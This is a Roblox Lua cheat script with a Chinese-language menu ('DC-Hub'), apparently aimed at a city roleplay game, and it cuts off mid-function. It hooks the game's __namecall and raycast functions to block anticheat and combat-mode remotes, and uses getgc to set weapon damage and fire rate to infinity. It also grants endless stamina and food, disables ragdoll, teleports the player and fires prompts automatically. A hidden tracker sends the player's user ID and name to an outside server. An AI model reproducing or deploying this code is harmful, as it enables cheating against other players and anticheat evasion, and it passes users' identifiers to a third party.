RunService.Heartbeat:Connect(function()
    if rainbowGradient and rainbowGradient.Parent then
        rainbowGradient.Rotation = (rainbowGradient.Rotation + 1.5) % 360
    end
end)

local originalOpen = Window.Open
Window.Open = function(...)
    local result = originalOpen(...)
    wait(0.5)
    setupRainbowText()
    return result
end

    mainWindow:Tag({ Title = "v2.0", Color = Color3.fromHex("#30ff6a") })

mainWindow:EditOpenButton({
    Title = "DC-<font color='#00FF00'>Hub</font>",
    Icon = "crown",
    CornerRadius = UDim.new(1,16),
    StrokeThickness = 1.5,
Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Color3.fromHex("FF1493")),
    ColorSequenceKeypoint.new(0.3, Color3.fromHex("FF69B4")),
    ColorSequenceKeypoint.new(0.6, Color3.fromHex("FFB6C1")),
    ColorSequenceKeypoint.new(1, Color3.fromHex("FFC0CB"))
}),
Draggable = true,
StrokeColor = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 20, 147)),
    ColorSequenceKeypoint.new(0.2, Color3.fromRGB(255, 105, 180)),
    ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 182, 193)),
    ColorSequenceKeypoint.new(0.6, Color3.fromRGB(255, 192, 203)),
    ColorSequenceKeypoint.new(0.8, Color3.fromRGB(255, 105, 180)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 20, 147))
}),
})
local mainFrame = mainWindow.UIElements.Main
if mainFrame then
    local stroke = Instance.new("UIStroke")
    stroke.Name = "MainBorder"
    stroke.Thickness = 3
    stroke.Color = Color3.new(1, 1, 1)
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    stroke.LineJoinMode = Enum.LineJoinMode.Round
    stroke.Enabled = borderEnabled
    stroke.Parent = mainFrame
    local gradient = Instance.new("UIGradient")
    gradient.Name = "BorderGradient"
    gradient.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromHex("FF0000")),
        ColorSequenceKeypoint.new(0.16, Color3.fromHex("FFA500")),
        ColorSequenceKeypoint.new(0.33, Color3.fromHex("FFFF00")),
        ColorSequenceKeypoint.new(0.5, Color3.fromHex("00FF00")),
        ColorSequenceKeypoint.new(0.66, Color3.fromHex("0000FF")),
        ColorSequenceKeypoint.new(0.83, Color3.fromHex("4B0082")),
        ColorSequenceKeypoint.new(1, Color3.fromHex("EE82EE"))
    })
    gradient.Rotation = 0
    gradient.Parent = stroke
    if settings.isBorderRainbow then
        applyBorderColor(nil, true)
    elseif settings.borderColor then
        applyBorderColor(settings.borderColor, false)
    else
        applyBorderColor(nil, true)
    end
end
local MainTab = mainWindow:Tab({ Title = "主页", Icon = "home", Locked = false })
MainTab:Paragraph({
    Title = "HAO Hub",
    Desc = "圣奥里脚本",
    Image = "zap",
    ImageSize = 32
})
MainTab:Paragraph({
    Title = "玩家",
    Desc = "当前服务器ID: " .. game.PlaceId,
    Image = "users",
    ImageSize = 32
})
local run = function(func) func() end

run(function()
    _G.CashConfig = {
        dataFetched = {
            cash = false
        }
    }
end)

run(function()
    _G.CashServices = {
        Players = game:GetService("Players"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    _G.CashLabels = {
        cash = MainTab:Paragraph({
            Title = "您的金钱:",
            Desc = "暂无数据",
            Image = "star",
            ImageSize = 25,
        })
    }
end)

run(function()
    local Players = _G.CashServices.Players
    local LocalPlayer = _G.CashServices.LocalPlayer
    local labels = _G.CashLabels
    local dataFetched = _G.CashConfig.dataFetched

    local lastCash = nil

    local function getCashText()
        local ok, text = pcall(function()
            local money = LocalPlayer.PlayerGui.GlobalGui.Left.Top.Stats.Money
            if not money then return nil end
            return money.Cash.Text
        end)
        if ok and text and text ~= "" then
            return text
        end
        return nil
    end

    local function updateCash()
        local cashText = getCashText()
        if cashText and cashText ~= lastCash and labels.cash then
            labels.cash:SetDesc(cashText)
            lastCash = cashText
            dataFetched.cash = true
            return true
        end
        return false
    end

    _G.CashUpdater = {
        update = function()
            updateCash()
        end,

        allDataFetched = function()
            for _, fetched in pairs(dataFetched) do
                if not fetched then
                    return false
                end
            end
            return true
        end
    }

    spawn(function()
        while true do
            task.wait(1)
            updateCash()
        end
    end)
end)

run(function()
    _G.CashUpdater.update()
end)

run(function()
    local LocalPlayer = _G.CashServices.LocalPlayer
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(0.5)
        _G.CashUpdater.update()
    end)
end)

run(function()
    spawn(function()
        while not _G.CashUpdater.allDataFetched() do
            task.wait(15)
            _G.CashUpdater.update()
        end
    end)
end)

do
    local _licLabel = nil
    pcall(function()
        _licLabel = MainTab:Paragraph({
            Title = "授权信息",
            Desc = "读取中...",
            Image = "key",
            ImageSize = 28
        })
    end)
    
    if _licLabel then
        local function _setL(txt)
            if _licLabel.SetDesc then
                pcall(function() _licLabel:SetDesc(txt) end)
            elseif _licLabel.Desc then
                pcall(function() _licLabel.Desc = txt end)
            end
        end
        
        local exeCount = 0
        local countFile = "sjxjksndhuzknehejmshzh.txt"
        pcall(function()
            if isfile and isfile(countFile) then
                local data = readfile(countFile)
                if data then
                    exeCount = tonumber(data) or 0
                end
            end
            exeCount = exeCount + 1
            if writefile then
                writefile(countFile, tostring(exeCount))
            end
        end)
        la_executions = exeCount
        
        pcall(function()
            local parts = {}
            if la_script_name then parts[#parts + 1] = tostring(la_script_name) end
            if la_is_premium then
                parts[#parts + 1] = "付费授权"
            else
                parts[#parts + 1] = "广告/免费"
            end
            if la_seconds_left then
                parts[#parts + 1] = "剩余 " .. tostring(math.floor(la_seconds_left / 60)) .. " 分钟"
            end
            
            if la_executions then
                parts[#parts + 1] = "执行 " .. tostring(la_executions) .. " 次"
            end
            
            if la_discord_name and la_discord_name ~= "N/A" then
                parts[#parts + 1] = "Discord: " .. tostring(la_discord_name)
            end
            if not la_exists then
                parts[#parts + 1] = "(本地运行)"
            end
            _setL(table.concat(parts, " · "))
        end)
    end
end

do
    local _statLabel = nil
    pcall(function()
        _statLabel = MainTab:Paragraph({
            Title = "脚本用户统计",
            Desc = "统计中...",
            Image = "users",
            ImageSize = 32
        })
    end)

    local _setDesc = nil
    if _statLabel then
        if _statLabel.SetDesc then
            _setDesc = function(txt) _statLabel:SetDesc(txt) end
        elseif _statLabel.SetTitle then
            _setDesc = function(txt) _statLabel:SetTitle(txt) end
        elseif _statLabel.Update then
            _setDesc = function(txt) _statLabel:Update({ Desc = txt }) end
        else
            _setDesc = function(txt) _statLabel.Desc = txt end
        end
    end

    local _lastTxt = nil
    local _shown = false

    local function _showStat(o, t, s)
        local txt = string.format("在线 %d 人 · 累计 %d 人 · 本服 %d 人", tonumber(o) or 0, tonumber(t) or 0, tonumber(s) or 0)
        if _shown and txt == _lastTxt then return end
        if _setDesc then
            local ok = pcall(_setDesc, txt)
            if ok then
                _lastTxt = txt
                _shown = true
            else
                _shown = false
            end
        end
    end

    task.spawn(function()
        local HS = game:GetService("HttpService")
        local Players = game:GetService("Players")
        local LocalPlayer = Players.LocalPlayer

        if not LocalPlayer then
            LocalPlayer = Players:WaitForChild("LocalPlayer", 10)
        end
        if not LocalPlayer then return end

        task.wait(0.5)

        local URL = "https://mc.pycraft.xyz/toolcount"
        local uid = tostring(LocalPlayer.UserId)
        local uname = HS:UrlEncode(LocalPlayer.Name)

        local req = request or http_request or (syn and syn.request) or (http and http.request)

        local function get(u)
            if req then
                local ok, res = pcall(req, { Url = u, Method = "GET" })
                if ok and res then
                    local b = res.Body or res.body
                    if type(b) == "string" and b ~= "" then
                        return b
                    end
                end
            end
            local ok2, b = pcall(function() return game:HttpGet(u) end)
            if ok2 and type(b) == "string" and b ~= "" then
                return b
            end
            return nil
        end

        local function decode(body)
            local ok, data = pcall(function() return HS:JSONDecode(body) end)
            if ok and type(data) == "table" then return data end
            return nil
        end

        local function pick(data, ...)
            local keys = { ... }
            for _, k in ipairs(keys) do
                if data[k] ~= nil then return data[k] end
            end
            for _, k in ipairs(keys) do
                local lk = string.lower(k)
                for dk, dv in pairs(data) do
                    if string.lower(dk) == lk then return dv end
                end
            end
            return nil
        end

        local function sendHeartbeat()
            task.spawn(function()
                pcall(get, URL .. "/heartbeat?uid=" .. uid .. "&name=" .. uname)
            end)
        end

        local ANIMATION_ID = "rbxassetid://507770239"

        local function getPlrPos(p)
            if not p then
                return nil
            end
            local ch = p.Character
            if ch then
                local part = ch:FindFirstChild("HumanoidRootPart")
                    or ch:FindFirstChild("UpperTorso")
                    or ch:FindFirstChild("Torso")
                    or ch:FindFirstChild("Head")
                if part and part.Position.Magnitude > 1 then
                    return part.Position
                end
            end
            local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
            if ap and typeof(ap) == "Vector3" then
                return ap
            end
            return nil
        end

        local function isPlayingSecretAnimation(character)
            if not character or not character.Parent then return false end
            local humanoid = character:FindFirstChildOfClass("Humanoid")
            local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
            if not animator then return false end
            local ok, tracks = pcall(function()
                return animator:GetPlayingAnimationTracks()
            end)
            if not ok or not tracks then return false end
            for _, track in ipairs(tracks) do
                local anim = track.Animation
                if anim and anim.AnimationId == ANIMATION_ID then
                    local speed = track.Speed
                    if speed > 0.0117 and speed < 0.0119 then
                        return true
                    end
                end
            end
            return false
        end

        local function scanAndCache()
            if not genv.PiScriptUsers then genv.PiScriptUsers = {} end
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= LocalPlayer then
                    local character = player.Character
                    if character and character.Parent then
                        local humanoid = character:FindFirstChildOfClass("Humanoid")
                        local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
                        if animator and isPlayingSecretAnimation(character) then
                            if not table.find(genv.PiScriptUsers, player.UserId) then
                                table.insert(genv.PiScriptUsers, player.UserId)
                            end
                        end
                    end
                end
            end
        end

        local function cleanLeftUsers()
            if not genv.PiScriptUsers then genv.PiScriptUsers = {} end
            local stillInGame = {}
            for _, p in ipairs(Players:GetPlayers()) do
                stillInGame[p.UserId] = true
            end
            for i = #genv.PiScriptUsers, 1, -1 do
                if not stillInGame[genv.PiScriptUsers[i]] then
                    table.remove(genv.PiScriptUsers, i)
                end
            end
        end

        local function countCachedUsers()
            cleanLeftUsers()
            return #(genv.PiScriptUsers or {})
        end

        Players.PlayerRemoving:Connect(function(player)
            if genv.PiScriptUsers then
                local idx = table.find(genv.PiScriptUsers, player.UserId)
                if idx then
                    table.remove(genv.PiScriptUsers, idx)
                end
            end
        end)

        sendHeartbeat()

        local INTERVAL = 3
        local hbAccum = INTERVAL * 3
        local failCount = 0

        while true do
            local body = get(URL .. "/count")
            local data = body and decode(body)

            if data then
                failCount = 0
                local online = pick(data, "online", "Online", "onlineCount", "online_count", "onlines")
                local total  = pick(data, "total", "Total", "totalCount", "total_count", "totals", "all")

                scanAndCache()
                local userCount = countCachedUsers()

                _showStat(online, total, userCount)
            else
                failCount = failCount + 1
            end

            if hbAccum >= INTERVAL * 3 then
                sendHeartbeat()
                hbAccum = 0
            end
            hbAccum = hbAccum + INTERVAL

            local waitTime = INTERVAL
            if failCount > 0 then
                waitTime = math.min(INTERVAL * failCount, 9)
            end
            task.wait(waitTime)
        end
    end)
end

local SettingsTab = mainWindow:Tab({ Title = "UI设置", Icon = "settings", Locked = false })
SettingsTab:Toggle({
    Title = "自定义光标",
    Value = false,
    Callback = function(v)
        mainWindow:ToggleCustomCursor(v)
    end
})
SettingsTab:Dropdown({
    Title = "通知位置",
    Values = { "左", "右" },
    Value = "右",
    Callback = function(v)
        WindUI:SetNotifySide(v == "左" and "Left" or "Right")
    end
})
SettingsTab:Dropdown({
    Title = "DPI缩放",
    Values = { "50%", "75%", "100%", "125%", "150%", "175%", "200%" },
    Value = "100%",
    Callback = function(v)
        local dpiValue = tonumber(v:gsub("%%", ""))
        if not dpiValue then return end
        mainWindow:SetDPIScale(dpiValue / 100)
    end
})
SettingsTab:Keybind({
    Title = "菜单按键",
    Value = "RightShift",
    Callback = function(v)
        mainWindow:SetToggleKey(Enum.KeyCode[v])
    end
})
SettingsTab:Divider()
SettingsTab:Toggle({
    Title = "随机背景图",
    Value = settings.randomBg,
    Callback = function(s)
        settings.randomBg = s
        saveSettings(settings)
        WindUI:Notify({
            Title = "背景设置",
            Content = s and "已启用随机背景" or "已切换为纯黑",
            Duration = 2
        })
        createMainWindow()
    end
})
SettingsTab:Divider()
SettingsTab:Toggle({
    Title = "启用边框颜色",
    Value = borderEnabled,
    Callback = function(v)
        borderEnabled = v
        settings.borderEnabled = v
        saveSettings(settings)
        local mainFrame = mainWindow and mainWindow.UIElements and mainWindow.UIElements.Main
        if mainFrame then
            local stroke = mainFrame:FindFirstChild("MainBorder")
            if stroke then
                stroke.Enabled = v
                if v then
                    if settings.isBorderRainbow then
                        applyBorderColor(nil, true)
                    elseif settings.borderColor then
                        applyBorderColor(settings.borderColor, false)
                    else
                        applyBorderColor(nil, true)
                    end
                end
            end
        end
        WindUI:Notify({
            Title = "边框颜色",
            Content = v and "已启用边框" or "已禁用边框",
            Duration = 2
        })
    end
})
SettingsTab:Dropdown({
    Title = "边框颜色",
    Values = {"旋转彩虹", "默认白色", "红色", "橙色", "黄色", "绿色", "青色", "蓝色", "紫色", "粉色"},
    Value = settings.isBorderRainbow and "旋转彩虹" or "默认白色",
    Callback = function(v)
        if v == "旋转彩虹" then
            applyBorderColor(nil, true)
        elseif v == "默认白色" then
            applyBorderColor(Color3.new(1, 1, 1), false)
            WindUI:Notify({
                Title = "边框颜色",
                Content = "已设置为白色",
                Duration = 2
            })
        else
            local colorMap = {
                ["红色"] = Color3.fromHex("FF0000"),
                ["橙色"] = Color3.fromHex("FF8C00"),
                ["黄色"] = Color3.fromHex("FFFF00"),
                ["绿色"] = Color3.fromHex("00FF00"),
                ["青色"] = Color3.fromHex("00FFFF"),
                ["蓝色"] = Color3.fromHex("0066FF"),
                ["紫色"] = Color3.fromHex("9B59B6"),
                ["粉色"] = Color3.fromHex("FF69B4")
            }
            local color = colorMap[v]
            if color then
                applyBorderColor(color, false)
                WindUI:Notify({
                    Title = "边框颜色",
                    Content = "已设置为" .. v,
                    Duration = 2
                })
            end
        end
    end
})
SettingsTab:Divider()
SettingsTab:Dropdown({
    Title = "文字颜色",
    Values = {"默认", "青色", "粉色", "紫色", "橙色", "红色", "绿色", "蓝色", "黄色", "白色", "彩虹"},
    Value = "默认",
    Callback = function(v)
        local colorMap = {
            ["默认"] = nil,
            ["青色"] = Color3.fromHex("00FFFF"),
            ["粉色"] = Color3.fromHex("FF69B4"),
            ["紫色"] = Color3.fromHex("9B59B6"),
            ["橙色"] = Color3.fromHex("FF8C00"),
            ["红色"] = Color3.fromHex("FF0000"),
            ["绿色"] = Color3.fromHex("00FF00"),
            ["蓝色"] = Color3.fromHex("0066FF"),
            ["黄色"] = Color3.fromHex("FFFF00"),
            ["白色"] = Color3.fromHex("FFFFFF"),
            ["彩虹"] = "rainbow"
        }
        selectedColor = colorMap[v]
        isRainbow = (v == "彩虹")
    end
})
SettingsTab:Button({
    Title = "确认应用文字颜色",
    Icon = "check",
    Callback = function()
        if selectedColor == "rainbow" then
            local themes = WindUI.GetThemes()
            if themes and themes.Dark then
                themes.Dark.Text = Color3.fromHSV(0, 1, 1)
                themes.Dark.Placeholder = Color3.fromHSV(0, 1, 1)
                themes.Dark.Button = Color3.fromHSV(0, 1, 1)
                themes.Dark.TabTitle = Color3.fromHSV(0, 1, 1)
            end
            WindUI:SetTheme("Dark")
            local rainbowHue = 0
            if rainbowConnection then
                rainbowConnection:Disconnect()
                rainbowConnection = nil
            end
            rainbowConnection = game:GetService("RunService").Heartbeat:Connect(function()
                if themes and themes.Dark then
                    rainbowHue = (rainbowHue + 0.005) % 1
                    themes.Dark.Text = Color3.fromHSV(rainbowHue, 1, 1)
                    themes.Dark.Placeholder = Color3.fromHSV(rainbowHue, 1, 1)
                    themes.Dark.Button = Color3.fromHSV(rainbowHue, 1, 1)
                    themes.Dark.TabTitle = Color3.fromHSV(rainbowHue, 1, 1)
                    WindUI:SetTheme("Dark")
                end
            end)

            WindUI:Notify({
                Title = "彩虹已启用",
                Content = "文字颜色开始流动",
                Duration = 2
            })
        elseif selectedColor then
            if rainbowConnection then
                rainbowConnection:Disconnect()
                rainbowConnection = nil
            end
            local themes = WindUI.GetThemes()
            if themes and themes.Dark then
                themes.Dark.Text = selectedColor
                themes.Dark.Placeholder = selectedColor
                themes.Dark.Button = selectedColor
                themes.Dark.TabTitle = selectedColor
            end
            WindUI:SetTheme("Dark")
            WindUI:Notify({
                Title = "颜色已应用",
                Content = "文字颜色已更新",
                Duration = 2
            })
        else
            if rainbowConnection then
                rainbowConnection:Disconnect()
                rainbowConnection = nil
            end
            WindUI:Notify({
                Title = "提示",
                Content = "请先选择颜色",
                Duration = 2
            })
        end
    end
})
    local g    = game
    local P    = g.GetService
    local rs   = P(g, "ReplicatedStorage")
    local ws   = g.Workspace
    local run  = g:GetService("RunService")
    local plrs = g:GetService("Players")
    local uis  = g:GetService("UserInputService")
    local lp   = plrs.LocalPlayer
    if not lp then
        plrs:GetPropertyChangedSignal("LocalPlayer"):Wait()
        lp = plrs.LocalPlayer
    end

local rmt = rs:WaitForChild("Remote", 30)
if not rmt then return end
local pe = rmt:WaitForChild("PlayerEvent", 30)
local pf = rmt:WaitForChild("PlayerFunc", 30)
if not pe or not pf then return end
local ga = rs:FindFirstChild(S_ANA)
local gp = rs:FindFirstChild("Gameplay")
local ms = gp and gp:WaitForChild("Missions", 10)
local am = ms and ms:FindFirstChild("Active")
local sl = rs:FindFirstChild("Stuff") and rs.Stuff:FindFirstChild("Locations")
local bf = {}
local bi = {}
local hm = hookmetamethod
local gn = getnamecallmethod
local nc = newcclosure or function(x) return x end
local C = {
    ab = false, wc = false, sh = false, wsVal = 200, st = false, infFood = false,
    aM = false, aI = false, qI = false,
    ka = false, kaR = 35, kaCombatCheck = false, kaPoliceLock = false,
    kaMode = "标准模式",
    hb = false, hbSize = 30,
    fly = false, fS = 50,
    tpTarget = nil,
    farmBot = false,
    taxiBot = false,
    weaponMod = false,
    infAmmo = false,
    atmHack = false,
    bulletTrack = false,
    silentAim = false,
}

    local AimConfig = {
        fovsize = 300,
        fovlookAt = false,
        fovcolorFixed = Color3.fromRGB(255, 50, 50),
        fovcolorMode = "固定",
        colorSpeed = 2.0,
        fovthickness = 2,
        distance = 500,
        wallCheck = false,
        aliveCheck = false,
        prejudgingselfsighting = false,
        prejudgingselfsightingdistance = 100,
        priorityMode = "Smart",
    }
    local showFOVCircleFlag = false
    local JobColors = {
        ["警察"] = Color3.fromRGB(0, 100, 255),
        ["医生"] = Color3.fromRGB(0, 200, 0),
        ["消防员"] = Color3.fromRGB(255, 50, 0),
        ["军人"] = Color3.fromRGB(50, 150, 50),
        ["黑帮"] = Color3.fromRGB(150, 0, 150),
        ["平民"] = Color3.fromRGB(200, 200, 200),
        ["圣奥里公民"] = Color3.fromRGB(200, 200, 200),
        ["银行家"] = Color3.fromRGB(0, 200, 200),
        ["市长"] = Color3.fromRGB(255, 200, 0),
        ["记者"] = Color3.fromRGB(255, 150, 0),
        ["律师"] = Color3.fromRGB(150, 100, 200),
        ["囚犯"] = Color3.fromRGB(255, 150, 0),
        ["狱警"] = Color3.fromRGB(0, 150, 255),
        ["司机"] = Color3.fromRGB(100, 200, 255),
        ["厨师"] = Color3.fromRGB(255, 100, 0),
        ["建筑工"] = Color3.fromRGB(255, 200, 50),
        ["农民"] = Color3.fromRGB(50, 200, 50),
        ["矿工"] = Color3.fromRGB(200, 150, 100),
        ["渔夫"] = Color3.fromRGB(0, 150, 200),
        ["商人"] = Color3.fromRGB(255, 150, 200),
        ["学生"] = Color3.fromRGB(100, 100, 255),
        ["老师"] = Color3.fromRGB(200, 100, 50),
        ["工程师"] = Color3.fromRGB(255, 100, 100),
        ["科学家"] = Color3.fromRGB(0, 255, 150),
        ["飞行员"] = Color3.fromRGB(50, 200, 255),
        ["快递员"] = Color3.fromRGB(255, 180, 0),
        ["公交车司机"] = Color3.fromRGB(0, 180, 255),
        ["送货"] = Color3.fromRGB(255, 100, 50),
        ["转运"] = Color3.fromRGB(0, 200, 150),
        ["货物"] = Color3.fromRGB(150, 100, 0),
        ["医疗服务工作人员"] = Color3.fromRGB(0, 220, 100),
    }
    local allJobNames = {}
    for name, _ in pairs(JobColors) do
        table.insert(allJobNames, name)
    end

    local function GetPlayerJob(player)
        if player.Team then return player.Team.Name end
        return "平民"
    end

    local function GetJobColor(jobName)
        return JobColors[jobName] or Color3.fromRGB(200, 200, 200)
    end

    local function IsAlive(player)
        if not player then return false end
        local character = player.Character
        if not character then return false end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if not humanoid then return false end
        return humanoid.Health > 0
    end

    local function getTargetPart(character)
        if not character then return nil end
        return character:FindFirstChild("Head")
    end

    local oRay = ws.Raycast
    local oFP  = ws.FindPartOnRayWithIgnoreList
    local oFP2 = ws.FindPartOnRay
    hookfunction(ws.Raycast, function(self, o, d, p)
        if not C.wc then return nil end
        return oRay(self, o, d, p)
    end)
    hookfunction(ws.FindPartOnRayWithIgnoreList, function(self, r, i, ...)
        if not C.wc then return nil end
        return oFP(self, r, i, ...)
    end)
    hookfunction(ws.FindPartOnRay, function(self, r, ...)
        if not C.wc then return nil end
        return oFP2(self, r, ...)
    end)

    local o

    local function h(s, ...)
        if not o then return end
        local ok, m = pcall(gn)
        if not ok then return o(s, ...) end
        if m == "FireServer" then
            if s == ga then return end
            if s == pe then
                local a = (...)
                if type(a) == "string" and bf[a] then return end
            end
        elseif m == "InvokeServer" then
            if s == pf then
                local a = (...)
                if type(a) == "string" and bi[a] then return end
            end
        end
        return o(s, ...)
    end
    pcall(function()
        o = hm(g, "__namecall", nc(h))
    end)

    local function gc(p)
        if not p then return end
        local c = p.Character
        if not c then return end
        local hu = c:FindFirstChildOfClass("Humanoid")
        if not hu or hu.Health <= 0 then return end
        local r = c:FindFirstChild("HumanoidRootPart") or c:FindFirstChild("Torso") or c:FindFirstChild("UpperTorso")
        if not r then return end
        return c, hu, r
    end

    local function gmp()
        local _, _, r = gc(lp)
        return r and r.Position
    end

    local function ew()
        local c, hu = gc(lp)
        if not c then return end
        local t = c:FindFirstChildOfClass("Tool")
        if t then return t end
        local bp = lp:FindFirstChild("Backpack")
        if not bp then return end
        for _, v in ipairs(bp:GetChildren()) do
            if v:IsA("Tool") then
                hu:EquipTool(v)
                task.wait(0.15)
                return c:FindFirstChildOfClass("Tool")
            end
        end
    end
local function tp(pos)
        pcall(function()
            local c, hu, r = gc(lp)
            if not c or not r then return end
            local target = pos + Vector3.new(0, 3, 0)
            local d = (r.Position - target).Magnitude
            if d > 3 then
                task.spawn(function()
                    while true do
                        local cc, hh, rr = gc(lp)
                        if not cc or not rr then return end
                        local dir = target - rr.Position
                        local m = dir.Magnitude
                        if m < 0.5 then return end
                        local per = math.min(m, 1.0)
                        pcall(function()
                            rr.CFrame = rr.CFrame + dir.Unit * per
                        end)
                        task.wait()
                    end
                end)
                return
            end
            pcall(function()
                c:PivotTo(CFrame.new(target))
            end)
        end)
    end

    local function fp(p)
        if not p or not p.Parent then return end
        pcall(function()
            if fireproximityprompt then
                fireproximityprompt(p, 0)
                return
            end
        end)
        pcall(function()
            p.HoldDuration = 0
            p.Enabled = true
            p.RequiresLineOfSight = false
            p.MaxActivationDistance = 9999
            p:InputHoldBegin()
            task.wait(0.15)
            p:InputHoldEnd()
        end)
    end

    local function gpp(p)
        if not p then return end
        local pp = p.Parent
        if not pp then return end
        if pp:IsA("BasePart") then return pp.Position end
        if pp:IsA("Model") then
            local cp = pp.PrimaryPart or pp:FindFirstChildWhichIsA("BasePart")
            if cp then return cp.Position end
        end
        if pp:IsA("Attachment") then return pp.WorldPosition end
    end

    local aP = {}
    local aM = {}
    local ls = 0

    local function sc()
        if tick() - ls < 3 then return end
        ls = tick()
        aP = {}
        aM = {}
        pcall(function()
            for _, d in ipairs(ws:GetDescendants()) do
                if d:IsA("ProximityPrompt") then
                    local pos = gpp(d)
                    if pos then
                        table.insert(aP, {p = d, n = d.Name, ps = pos, pr = d.Parent, at = d.ActionText or "", ot = d.ObjectText or ""})
                    end
                elseif d:IsA("Model") and d.Name then
                    local n = d.Name
                    if n == "Vending Machine" or n == "Vendor" or n == "VendingMachine" or n == "ATM" then
                        local cp = d.PrimaryPart or d:FindFirstChildWhichIsA("BasePart")
                        if cp then
                            table.insert(aM, {m = d, n = n, ps = cp.Position})
                        end
                    end
                end
            end
        end)
    end

    local function fpb(pred)
        for _, m in ipairs(aP) do
            if pred(m) then return m end
        end
    end

    local function fnp(pred, mp)
        local best, bestD = nil, math.huge
        for _, m in ipairs(aP) do
            if pred(m) then
                local d = (m.ps - mp).Magnitude
                if d < bestD then
                    bestD = d
                    best = m
                end
            end
        end
        return best, bestD
    end

    function ModifyWeaponStats()
        if not C.weaponMod then return end
        local garbage = getgc(true)
        for _, tbl in pairs(garbage) do
            if type(tbl) == "table" then
                if rawget(tbl, "SHOOT_MODE") then
                    rawset(tbl, "SHOOT_MODE", 2)
                end
                if rawget(tbl, "RPM") then
                    rawset(tbl, "RPM", math.huge)
                end
                if rawget(tbl, "DAMAGE") then
                    rawset(tbl, "DAMAGE", math.huge)
                end
            end
        end
    end

    function SetupCharacter(char)
        local humanoid = char:WaitForChild("Humanoid")
        humanoid.Died:Connect(ModifyWeaponStats)
    end

    if LocalPlayer.Character then
        SetupCharacter(LocalPlayer.Character)
    end
    LocalPlayer.CharacterAdded:Connect(SetupCharacter)
    task.wait(0.2)
    ModifyWeaponStats()
    local DS = mainWindow:Section({ Title = "主要功能", Opened = true })
    local MT = DS:Tab({ Title = "主要", Icon = "sliders-h" })
local cm, chm
local lp         = game:GetService("Players").LocalPlayer
local RunService = game:GetService("RunService")
pcall(function()
    local fw = lp:WaitForChild("PlayerScripts", 15):WaitForChild("Framework", 15)
    if fw then
        pcall(function()
            cm = require(fw:WaitForChild("Core", 15))
        end)
        pcall(function()
            chm = require(fw:WaitForChild("Character", 15))
        end)
    end
end)

local staminaEnabled    = false
local foodEnabled       = false
local staminaConnection = nil
local foodConnection    = nil

local function startStaminaLoop()
    if staminaConnection then
        staminaConnection:Disconnect()
        staminaConnection = nil
    end

    if not staminaEnabled then return end
    staminaConnection = RunService.Heartbeat:Connect(function()
        if cm then
            pcall(function()
                cm.stamina = 100
            end)
        end
    end)
end

local function stopStaminaLoop()
    if staminaConnection then
        staminaConnection:Disconnect()
        staminaConnection = nil
    end
end

local function startFoodLoop()
    if foodConnection then
        foodConnection:Disconnect()
        foodConnection = nil
    end

    if not foodEnabled then return end
    foodConnection = RunService.Heartbeat:Connect(function()
        if cm then
            pcall(function()
                cm.food = 100
            end)
        end
    end)
end

local function stopFoodLoop()
    if foodConnection then
        foodConnection:Disconnect()
        foodConnection = nil
    end
end

MT:Toggle({
    Title = "无限体力",
    Default = false,
    Callback = function(Value)
        staminaEnabled = Value
        if Value then
            startStaminaLoop()
        else
            stopStaminaLoop()
        end
    end
})
MT:Toggle({
    Title = "无限饥饿",
    Default = false,
    Callback = function(Value)
        foodEnabled = Value
        if Value then
            startFoodLoop()
        else
            stopFoodLoop()
        end
    end
})
lp.CharacterAdded:Connect(function()
    task.wait(1)
    if staminaEnabled then
        startStaminaLoop()
    end
    if foodEnabled then
        startFoodLoop()
    end
end)
task.spawn(function()
    local oldNamecall = nil

    local function enableBlock()
        pcall(function()
            oldNamecall = hookmetamethod(game, "__namecall", function(self, ...)
                local args   = {...}
                local method = getnamecallmethod()
                if method == "FireServer" and args[1] == "combatMode" then
                    return nil
                end
                return oldNamecall(self, ...)
            end)
        end)
    end

    local function disableBlock()
        if oldNamecall then
            pcall(function()
                hookmetamethod(game, "__namecall", oldNamecall)
                oldNamecall = nil
            end)
        end
    end

    MT:Toggle({
        Title = "战斗拦截",
        Default = false,
        Callback = function(state)
            if state then
                enableBlock()
            else
                disableBlock()
            end
            WindUI:Notify({
                Title = "DC",
                Content = state and "已开启阻止战斗模式" or "已关闭阻止战斗模式",
                Duration = 2
            })
        end
    })
end)

MT:Divider()
run = function(func) func() end
run(function()
    local Ragdoll = require(game.ReplicatedStorage.Modules.Ragdoll)
    local noRagdollEnabled = false
    local originalActivate       = Ragdoll.activate
    local originalActivateServer = Ragdoll.activateServer
    Ragdoll.activate = function(character, enable, duration, ...)
        if noRagdollEnabled and enable then
            return
        end
        return originalActivate(character, enable, duration, ...)
    end

    if Ragdoll.activateServer then
        Ragdoll.activateServer = function(character, enable, duration, ...)
            if noRagdollEnabled and enable then
                return
            end
            return originalActivateServer(character, enable, duration, ...)
        end
    end

    MT:Toggle({
        Title = "防布娃娃",
        Default = false,
        Callback = function(state)
            noRagdollEnabled = state
        end
    })
end)

local run = function(func) func() end

run(function()
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local remote = ReplicatedStorage:FindFirstChild("Remote")
    local PlayerFunc = remote and remote:FindFirstChild("PlayerFunc")
    if not PlayerFunc then return end

    local enabled = false

    local flightConfig = {
        active = false,
        speed = 110000,     
        maxStepSize = 100,
        hrp = nil,
        connection = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end

        local char = LocalPlayer.Character
